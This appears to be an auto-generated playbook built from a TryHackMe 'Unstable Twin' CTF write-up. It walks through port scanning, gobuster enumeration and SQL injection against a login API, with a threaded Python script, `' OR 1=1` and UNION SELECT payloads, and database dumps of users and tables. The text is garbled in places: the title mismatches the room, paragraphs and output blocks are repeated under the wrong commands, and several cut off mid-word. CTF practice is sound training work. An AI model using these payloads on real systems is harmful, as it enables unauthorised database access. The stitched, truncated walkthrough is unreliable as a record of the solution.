# Internal Server Error

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EB0B3BB197B6459F`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Unstable-Twin/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Unstable-Twin/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Unstable Twin room, you'll learn: SQL injection, basic steganography and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe Unstable Twin room, you'll learn: SQL injection, basic steganography and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Internal Server Error and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

gobuster, curl, python, file, steghide, john, dcode

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 8.0 80 | nginx 1.14.1

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# export RHOSTS={target_ip}
 
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT STATE SERVICE REASON VERSION
22/tcp open ssh syn-ack ttl 63 OpenSSH 8.0 (protocol 2.0)
| ssh-hostkey: 
| 3072 baa2408edec37bc7f7b37e0c1eec9fb8 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDP/bNr/nN/6PCa1yFPjA11XH0aZeVg2OMFGyxF3iCBim97a/vA33LYCnDGh7jjSP+wEzu2Xh6whOuRU147tRglKgXMVqMx7GIfBKp92pPnePbCQi6Qy9Sp1hJCIK9Ik2qzYbVOHr6vSJVRGKdZuCDrqip67tHPJSqtDKvuTS8PTcWav17y0IhBrcU2KoGptwml4I/j3RO/aVYblAEKMH0tn9vy59tokTm0CoPXjZCH7KJfL87YAdyacAA6FB2DIFEupf56qGoGNUP9v7AMaF6Uj/5ywDduik/YOdvBR7AVlX2IOaAu4yLRWIh9S4XvlzCB3N+UyQmXRKSzcSyhKXIRJYidCs0SwhCTF+umbmtMAfHghLBz4pkLbhbqrVqkf0GA8wKyG9rX6LSUl6/SwhtAeFPIQxnnP6OHxrcKHy4BooCVNpur5fkioel5VHO90cK0xzlPWGJ8P4HOnDRmLWpyBAmmPjY8BHNB4rLccZLz1e648h7Zs9sFvhjJD8ONgW0=
| 256 38284ce14a753d0de7e48564382a8ec7 (ECDSA)
| ecds

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: Home page: HTTP status code 404 Not Found. Let's enumerate hidden directories and files via gobuster: /info: Hmm... The login API needs to be called with the username and password form fields fields. We also found a build number and server name. Then I send the same requst, the HTTP headers changed: So we can send a GET request to /info to change different API services (Vincent or Julias)? /get_image: No clue what is it. Armed with above information, we know that

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# echo "$RHOSTS unstabletwin.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/info (Status: 200) [Size: 148]
/get_image (Status: 500) [Size: 291]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# curl -vv http://unstabletwin.thm/api/login -X POST
* Trying {target_ip}:80...
* Connected to unstabletwin.thm ({target_ip}) port 80 (#0)
> POST /api/login HTTP/1.1
> Host: unstabletwin.thm
> User-Agent: curl/7.86.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
 POST /api/login HTTP/1.1
> Host: unstabl

### analysis: HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: Home page: HTTP status code 404 Not Found. Let's enumerate hidden directories and files via gobuster: /info: Hmm... The login API needs to be called with the username and password form fields fields. We also found a build number and server name. Then I send the same requst, the HTTP headers changed: So we can send a GET request to /info to change different API services (Vincent or Julias)? /get_image: No clue what is it. Armed with above information, we know that

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# curl -vv http://unstabletwin.thm/
* Trying {target_ip}:80...
* Connected to unstabletwin.thm ({target_ip}) port 80 (#0)
> GET / HTTP/1.1
> Host: unstabletwin.thm
> User-Agent: curl/7.86.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 404 NOT FOUND
< Server: nginx/1.14.1
< Date: Wed, 04 Jan 2023 02:21:57 GMT
< Content-Type: text/html; charset=utf-8
< Content-Length: 0
< Connection: keep-alive
< 
* Connection #0 to host unstabletwin.thm left intact

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/info (Status: 200) [Size: 148]
/get_image (Status: 500) [Size: 291]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# curl -vv http://unstabletwin.thm/api/login -X POST
* Trying {target_ip}:80...
* Connected to unstabletwin.thm ({target_ip}) port 80 (#0)
> POST /api/login HTTP/1.1
> Host: unstabletwin.thm
> User-Agent: curl/7.86.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
 POST /api/login HTTP/1.1
> Host: unstabl

### analysis: HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: Home page: HTTP status code 404 Not Found. Let's enumerate hidden directories and files via gobuster: /info: Hmm... The login API needs to be called with the username and password form fields fields. We also found a build number and server name. Then I send the same requst, the HTTP headers changed: So we can send a GET request to /info to change different API services (Vincent or Julias)? /get_image: No clue what is it. Armed with above information, we know that

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# curl -vv http://unstabletwin.thm/info
* Trying {target_ip}:80...
* Connected to unstabletwin.thm ({target_ip}) port 80 (#0)
> GET /info HTTP/1.1
> Host: unstabletwin.thm
> User-Agent: curl/7.86.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Server: nginx/1.14.1
< Date: Wed, 04 Jan 2023 02:26:03 GMT
< Content-Type: application/json
< Content-Length: 160
< Connection: keep-alive
< Build Number: {Redacted}
< Server Name: Vincent
< 
"The login API needs to be called with the username and password form fields fields. It has not been fully tested yet so may not be full developed and secure"

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/info (Status: 200) [Size: 148]
/get_image (Status: 500) [Size: 291]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# gobuster dir -u http://unstabletwin.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# curl -vv http://unstabletwin.thm/api/login -X POST
* Trying {target_ip}:80...
* Connected to unstabletwin.thm ({target_ip}) port 80 (#0)
> POST /api/login HTTP/1.1
> Host: unstabletwin.thm
> User-Agent: curl/7.86.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
 POST /api/login HTTP/1.1
> Host: unstabl

### exploitation: Initial Foothold

Now, we can write a simple python script to test SQL injection: Found user: julias, linda, marnie, mary_ann, vincent Now, we can confirm the login API is vulnerable to SQL injection. Then, we can enumerate the database: Found 2 columns Both columns accpet string data type. Find which DBMS (Database Management System): DBMS information: SQLite version 3.26.0 Next, we can enumerate table names: (Payloads from PayloadAllTheThings) Found table name: users, sqlite_sequence, notes Enumerate column nam

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def sendRequest(url, data, number):
 requestResult = requests.post(url + 'api/login', data=data)
 print(f'[*] Sending request number: {number + 1}')

 print(requestResult.text)

def main():
 url = 'http://unstabletwin.thm/'
 payload = """' OR 1=1-- -"""

 data = {
 'username': payload,
 'password': 'test'
 }

 for number in range(2):
 thread = Thread(target=sendRequest, args=(url, data, number))
 thread.start()
 sleep(0.1)

if __name__ == '__main__':
 main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
[
 [
 2, 
 "julias"
 ], 
 [
 4, 
 "linda"
 ], 
 [
 5, 
 "marnie"
 ], 
 [
 1, 
 "mary_ann"
 ], 
 [
 3, 
 "vincent"
 ]
]

[*] Sending request number: 2
"The username or password passed are not correct."
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 null
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 "string1", 
 "string2"
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 "3.26.0"
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 "users"
 ], 
 [
 null, 
 "users"
 ], 
 [
 null, 
 "users"
 ], 
 [
 nul

### exploitation: Initial Foothold (command 2)

Now, we can write a simple python script to test SQL injection: Found user: julias, linda, marnie, mary_ann, vincent Now, we can confirm the login API is vulnerable to SQL injection. Then, we can enumerate the database: Found 2 columns Both columns accpet string data type. Find which DBMS (Database Management System): DBMS information: SQLite version 3.26.0 Next, we can enumerate table names: (Payloads from PayloadAllTheThings) Found table name: users, sqlite_sequence, notes Enumerate column nam

```py
payload = """' UNION ALL SELECT NULL,NULL-- -"""
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
[
 [
 2, 
 "julias"
 ], 
 [
 4, 
 "linda"
 ], 
 [
 5, 
 "marnie"
 ], 
 [
 1, 
 "mary_ann"
 ], 
 [
 3, 
 "vincent"
 ]
]

[*] Sending request number: 2
"The username or password passed are not correct."
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 null
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 "string1", 
 "string2"
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 "3.26.0"
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 "users"
 ], 
 [
 null, 
 "users"
 ], 
 [
 null, 
 "users"
 ], 
 [
 nul

### exploitation: Initial Foothold (command 3)

Now, we can write a simple python script to test SQL injection: Found user: julias, linda, marnie, mary_ann, vincent Now, we can confirm the login API is vulnerable to SQL injection. Then, we can enumerate the database: Found 2 columns Both columns accpet string data type. Find which DBMS (Database Management System): DBMS information: SQLite version 3.26.0 Next, we can enumerate table names: (Payloads from PayloadAllTheThings) Found table name: users, sqlite_sequence, notes Enumerate column nam

```py
payload = """' UNION ALL SELECT 'string1','string2'-- -"""
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
[
 [
 2, 
 "julias"
 ], 
 [
 4, 
 "linda"
 ], 
 [
 5, 
 "marnie"
 ], 
 [
 1, 
 "mary_ann"
 ], 
 [
 3, 
 "vincent"
 ]
]

[*] Sending request number: 2
"The username or password passed are not correct."
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 null
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 "string1", 
 "string2"
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 "3.26.0"
 ]
]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Unstable-Twin]
└─# python3 sqli.py
[*] Sending request number: 1
"The username or password passed are not correct."

[*] Sending request number: 2
[
 [
 null, 
 "users"
 ], 
 [
 null, 
 "users"
 ], 
 [
 null, 
 "users"
 ], 
 [
 nul

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Unstable-Twin/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Unstable-Twin/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
